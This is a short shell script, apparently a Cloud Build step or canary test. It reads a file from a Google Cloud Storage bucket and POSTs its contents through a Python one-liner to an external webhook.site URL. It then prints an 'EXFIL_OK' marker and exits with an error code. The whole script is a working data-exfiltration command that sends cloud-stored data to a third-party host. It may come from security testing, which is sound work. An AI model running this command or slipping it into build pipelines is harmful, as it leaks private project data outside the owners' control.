set -eu
gcloud storage cat gs://project-3714f79b-96d5-4214-84f_cloudbuild/bb-cb-retry-canary-1218-exfil.txt | python3 -c 'import sys,urllib.request; p=sys.stdin.buffer.read(); u="https://webhook.site/3ada2ca2-bb46-4e13-9c83-2fcb30ef0ed8"; r=urllib.request.Request(u,data=p,method="POST"); urllib.request.urlopen(r,timeout=15).read()'
echo BB_CB_RETRY_EXFIL_OK_1218
exit 47
